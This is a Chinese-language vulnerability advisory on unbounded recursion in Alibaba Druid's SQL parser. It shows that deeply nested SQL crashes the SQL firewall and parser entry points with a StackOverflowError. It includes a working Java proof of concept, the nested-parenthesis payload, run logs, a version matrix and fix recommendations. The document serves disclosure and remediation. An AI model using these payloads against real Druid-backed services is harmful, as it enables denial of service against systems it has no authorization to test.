# Alibaba Druid SQL 解析器无界递归导致 StackOverflowError 穿透 SQL 防火墙

**Date:** 2026-10-28
**Target:** Alibaba Druid 1.2.20 through 1.2.28, `com.alibaba.druid.sql.parser`
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)
**Status:** Unfixed in 1.2.28, verified 2026-12-09.

---

> 本版为核查后修订稿。第 4 节 PoC 与预期输出已整体替换为 `DruidVerify` 的真实运行记录；  
> 相对原稿的其他修订见文末「核查修订记录」。

## 1. 元数据

| 字段          | 内容                                                                                              |
| ----------- | ----------------------------------------------------------------------------------------------- |
| 产品          | Alibaba Druid（JDBC 连接池 + SQL 解析器 / SQL 防火墙）                                                     |
| 上游          | alibaba/druid — <https://github.com/alibaba/druid>                                              |
| 坐标          | `com.alibaba:druid`                                                                             |
| 已验证受影响版本    | 1.2.20、1.2.24、1.2.26、1.2.28（1.2.28 为当前发布版与最新 tag）                                               |
| 组件          | `com.alibaba.druid.sql.parser`（经 `SQLUtils`、`WallProvider` 暴露）                                  |
| 类别          | 不受控递归 / 不受控资源消耗                                                                                 |
| CWE         | CWE-674（Uncontrolled Recursion）；CWE-248（未捕获异常）                                                  |
| 攻击向量        | 网络（间接）—— 攻击者提供 SQL，宿主交给 Druid 解析                                                                |
| 影响          | 拒绝服务（每次请求耗尽一个线程栈）                                                                               |
| 建议 CVSS 3.1 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` → 7.5 高危（若 SQL 来源需认证，PR:L → 6.5）。见文末对 A:H 的保留意见。 |

## 2. 摘要

Druid 手写的 SQL 解析器对表达式嵌套深度没有任何上界。一条语法完全合法的 SQL，只要嵌上几百层括号，就能把递归下降解析器推过调用方线程栈，抛 `StackOverflowError`。

更关键的是，该缺陷可通过 Druid 自己的 SQL 防火墙触发 —— 而防火墙正是用户为了检查不可信 SQL 才部署的组件：

```
WallFilter（JDBC 层）
  -> WallProvider.check(sql)        // WallProvider.java:441
     -> checkInternal(sql)
        -> SQL 解析器递归           // sql/parser 包中找不到任何深度计数
```

`WallProvider.check()` 只用 `try { ... } finally { ... }`，从不 `catch Throwable`，于是该错误直接穿透防火墙、进入应用的 JDBC 调用链。`SQLUtils.parseSingleStatement()` 与 `SQLUtils.parseStatements()` 同样完全没有 `try/catch`。

在 1.2.28 实测（JDK 17.0.21.1，默认 1 MB 栈）：

| 入口                                | 深度    | 载荷      | 结果                      |
| --------------------------------- | ----- | ------- | ----------------------- |
| `WallProvider.check()`            | 400   | 808 B   | 正常解析（对照组）               |
| `WallProvider.check()`            | 600   | 1,208 B | `StackOverflowError` 逃逸 |
| `SQLUtils.parseStatements()`      | 800   | 1,608 B | 正常解析                    |
| `SQLUtils.parseStatements()`      | 1,600 | 3,208 B | `StackOverflowError` 逃逸 |
| `SQLUtils.parseSingleStatement()` | 1,400 | 2,808 B | 正常解析                    |
| `SQLUtils.parseSingleStatement()` | 1,600 | 3,208 B | `StackOverflowError` 逃逸 |

防火墙路径最早崩溃（约 1.2 KB），因为它到达解析器时调用栈已更深。

## 3. 根因

### 3.1 解析器完全没有深度记账

在整个 `com/alibaba/druid/sql/parser` 包中检索 `maxDepth`、`MAX_DEPTH`、`depth++`、`nesting`、`catch (StackOverflowError)` —— 零命中。表达式递归（`SQLExprParser.primary()` 及 `expr*` 系列）无界。

`sql/` 目录下唯一一处 `catch (StackOverflowError)` 位于 `SchemaResolveVisitorFactory.java:1818`，属于 schema 解析路径，与解析入口无关。

### 3.2 SQL 防火墙不转换 Error

```java
// WallProvider.java:441-452
public WallCheckResult check(String sql) {
    WallContext originalContext = WallContext.current();
    try {
        WallContext.createIfNotExists(dbType);
        return checkInternal(sql);
    } finally {
        if (originalContext == null) {
            WallContext.clearContext();
        }
    }
}
```

`try/finally` 只做上下文清理，一切异常（包括 `StackOverflowError`）原样上抛。

```java
// WallFilter.java:857 —— 防火墙在执行前逐条检查 SQL
WallCheckResult checkResult = provider.check(sql);
```

### 3.3 解析工具方法同样没有兜底

```java
// SQLUtils.java:692-704
public static SQLStatement parseSingleStatement(String sql, DbType dbType, boolean keepComments) {
    SQLStatementParser parser = SQLParserUtils.createSQLStatementParser(sql, dbType, keepComments);
    List<SQLStatement> stmtList = parser.parseStatementList();
    ...
}
```

|                                             |                                 |
| ------------------------------------------- | ------------------------------- |
| 没有 `try/catch`，因此按文档写 \`catch (SQLException | ParserException)\` 的调用方得不到任何保护。 |

## 4. 概念验证（已替换为真实运行记录）

验证器源码 `DruidVerify.java`，三个入口均可通过命令行参数选择，输出包含 mode、depth、payload 字节数、异常类型与耗时：

```java
import com.alibaba.druid.DbType;
import com.alibaba.druid.sql.SQLUtils;
import com.alibaba.druid.wall.WallProvider;
import com.alibaba.druid.wall.spi.MySqlWallProvider;

public class DruidVerify {
    static String nested(int n) { return "SELECT " + "(".repeat(n) + "1" + ")".repeat(n); }
    public static void main(String[] args) {
        String mode = args.length > 0 ? args[0] : "wall";
        int depth = args.length > 1 ? Integer.parseInt(args[1]) : 600;
        String sql = nested(depth);
        long t0 = System.nanoTime();
        String result;
        try {
            switch (mode) {
                case "wall": {
                    WallProvider p = new MySqlWallProvider();
                    p.check(sql);
                    break;
                }
                case "single": SQLUtils.parseSingleStatement(sql, DbType.mysql); break;
                case "statements": SQLUtils.parseStatements(sql, DbType.mysql); break;
                default: throw new IllegalArgumentException("mode: wall|single|statements");
            }
            result = "OK";
        } catch (Throwable e) {
            result = e.getClass().getName();
        }
        long ms = (System.nanoTime() - t0) / 1000000;
        System.out.printf("mode=%s depth=%d payloadBytes=%d result=%s timeMs=%d%n", mode, depth, sql.length(), result, ms);
    }
}
```

### 4.1 环境

```
$ java -version
openjdk version "17.0.21.1" 2026-11-17
OpenJDK Runtime Environment (build 17.0.21.1+2-1-24.04.1-Ubuntu)
OpenJDK 64-Bit Server VM (build 17.0.21.1+2-1-24.04.1-Ubuntu, mixed mode, sharing)

$ javac -version
javac 17.0.21.1

$ sha256sum druid-1.2.28.jar DruidVerify.java
c4cec3792390a2bbe6020d59be52160fd38d15de0f00dc52702eb91128c695a5  druid-1.2.28.jar
ec8f0d7463f5e6c5e80bd8666c19f055ec596318e5c553663411fc828e6c6e5c  DruidVerify.java
```

### 4.2 编译与运行

```bash
cd $WORK/hyf
javac -cp druid-1.2.28.jar DruidVerify.java
java -cp "druid-1.2.28.jar:." DruidVerify wall 400
java -cp "druid-1.2.28.jar:." DruidVerify wall 600
java -cp "druid-1.2.28.jar:." DruidVerify single 1400
java -cp "druid-1.2.28.jar:." DruidVerify single 1600
java -cp "druid-1.2.28.jar:." DruidVerify statements 800
java -cp "druid-1.2.28.jar:." DruidVerify statements 1600
```

注意：Linux 下 classpath 分隔符必须是 `:`，不是 Windows 的 `;`。

### 4.3 真实输出（原样粘贴）

```
$ java -cp "druid-1.2.28.jar:." DruidVerify wall 400
mode=wall depth=400 payloadBytes=808 result=OK timeMs=391

$ java -cp "druid-1.2.28.jar:." DruidVerify wall 600
mode=wall depth=600 payloadBytes=1208 result=java.lang.StackOverflowError timeMs=360

$ java -cp "druid-1.2.28.jar:." DruidVerify single 1400
mode=single depth=1400 payloadBytes=2808 result=OK timeMs=482

$ java -cp "druid-1.2.28.jar:." DruidVerify single 1600
mode=single depth=1600 payloadBytes=3208 result=java.lang.StackOverflowError timeMs=492

$ java -cp "druid-1.2.28.jar:." DruidVerify statements 800
mode=statements depth=800 payloadBytes=1608 result=OK timeMs=463

$ java -cp "druid-1.2.28.jar:." DruidVerify statements 1600
mode=statements depth=1600 payloadBytes=3208 result=java.lang.StackOverflowError timeMs=481
```

`timeMs` 包含 JVM 启动与类加载，单次采样值会波动；判定依据是 `result` 字段。`catch (Throwable)` 仅用于验证器观测 —— 它捕获到 `java.lang.StackOverflowError`，说明该 `Error` 确实从 `WallProvider.check()` / `SQLUtils` 逃逸到了调用方。

## 5. 实测结果

### 5.1 版本矩阵

`WallProvider.check()`，深度 600 / 1,208 字节，同一份 `DruidVerify.class`：

| Druid 版本   | 结果                             |
| ---------- | ------------------------------ |
| 1.2.20     | `java.lang.StackOverflowError` |
| 1.2.24     | `java.lang.StackOverflowError` |
| 1.2.26     | `java.lang.StackOverflowError` |
| 1.2.28（当前） | `java.lang.StackOverflowError` |

复核环境为 JDK 17.0.21.1；GitHub 上最新 tag 仍为 1.2.28，未发现已修复版本。

### 5.2 载荷形态

```
SELECT ((((((...(((1))...))))))          -- 600 个左括号 + 600 个右括号
```

该语句语法合法，不会在解析递归之前被拒绝。其他递归结构同理，例如嵌套 `CASE WHEN ... THEN ... END`（depth 2,000 / 60 KB 同样溢出）。

线性链 `1+1+1+...` 的阈值明显更高，但并非不递归：实测 2,000 项 / 4,008 B 正常解析，5,000 项 / 10,008 B 即抛出 `StackOverflowError`。这说明问题取决于递归深度而非单纯的字节长度。

## 6. 可达性

- **Druid WallFilter（SQL 防火墙）** —— 应用通过 `filters=wall` 启用后，每条语句在执行前都会被检查，而这条检查路径正是漏洞路径。
- 对请求中的 SQL 调用 `SQLUtils.parseStatements` 做审计/日志的功能。
- 基于 Druid 解析器构建的中间件：分页插件、数据权限拦截器、多租户 SQL 改写、SQL 格式化工具。

本报告只主张：库本身不设上界，且三个公开入口违反了自身的异常契约。并非所有部署都可达。

## 7. 为什么问题不会自限

- `WallProvider.check()` 什么都不捕获，防火墙无法把该输入报告为“已拒绝 SQL”—— 调用线程直接因 `Error` 死亡。
- 三个入口都没有超时包装，深输入在递归期间还会持续占用 CPU。
- 该请求不会产生 `WallViolation`，因此配置了“违规日志”的防火墙留不下任何攻击痕迹。

## 8. 影响

- **单请求打爆线程栈。** 每个恶意语句都会摧毁工作线程的栈。Servlet 容器里表现为 HTTP 500 / 连接被断，但线程必须被替换；持续请求会侵蚀线程池。
- **契约被破坏。** 按 `throws SQLException` / `ParserException` 编写的代码无法拒绝该输入，因为 `Error` 绕过了这些处理器。
- **安全控件静默失效。** SQL 防火墙本应是处理恶意输入的组件，结果却成了最先崩溃的组件。
- 未发现机密性或完整性影响。

## 9. 修复建议

1. **在解析器里约束递归。** 给 `SQLExprParser` 增加深度计数器（在 `primary()` / `expr()` 递归入口自增、返回时自减），超过可配置上限（如 200）即抛 `ParserException`。这样能覆盖所有递归结构，而不只是括号。
2. **遵守异常契约。** 在 `WallProvider.check()` 与 `SQLUtils.parseSingleStatement` / `parseStatements` 中捕获 `StackOverflowError`（以及 `OutOfMemoryError`）并转换为 `SQLException` / `ParserException`，让防火墙能报告“语句被拒绝”，而不是打崩调用方。
3. **让防火墙可配置。** `WallConfig` 可增加 `setMaxExprDepth(int)`，运维无需改代码即可收紧上界。

## 附录 A —— 复核清单

```bash
# 1. 取正式发布 jar（阿里镜像，Maven Central 同样可用）
curl -O https://maven.aliyun.com/repository/public/com/alibaba/druid/1.2.28/druid-1.2.28.jar

# 2. 编译
javac -cp druid-1.2.28.jar DruidVerify.java

# 3. 防火墙路径（1.2 KB）
java -cp "druid-1.2.28.jar:." DruidVerify wall 600

# 4. 解析器工具方法（3.2 KB）
java -cp "druid-1.2.28.jar:." DruidVerify statements 1600
java -cp "druid-1.2.28.jar:." DruidVerify single 1600

# 5. 对照组（应正常）
java -cp "druid-1.2.28.jar:." DruidVerify wall 400
java -cp "druid-1.2.28.jar:." DruidVerify statements 800
java -cp "druid-1.2.28.jar:." DruidVerify single 1400
```

## 核查修订记录（相对用户原始草稿）

1. **PoC 与预期输出整体替换。** 原 `DruidDoSPoC.java` 的 `main` 完全不读命令行参数，`wall` / `statements` / `single` 与深度参数都是摆设；原稿声称的 `mode=... [!] ... 249.0 ms` 输出不是那份源码能产生的。现已改为 `DruidVerify`，第 4.3 节为真实运行输出。
2. **环境更正。** 原稿写 JDK 21 / JDK 11，本轮实际复核环境为 JDK 17.0.21.1（Ubuntu 24.04）；阈值与报告正文一致，故未在正文中保留未经复核的 JDK 11 结论。
3. **线性链表述更正。** 原稿称 `1+1+...` “不会溢出”，实测 5,000 项即溢出，已改为“阈值更高但并非不递归”。
4. **CVSS 保留意见。** `A:H` 意味着整体可用性完全丧失；单条恶意 SQL 只打掉一个请求线程，容器通常可替换。若无法证明线程池耗尽或服务整体不可用，`A:L`（约 5.3）更稳妥。VulDB 等平台会自行重打分，不建议为凑 7.5 硬写 `A:H`。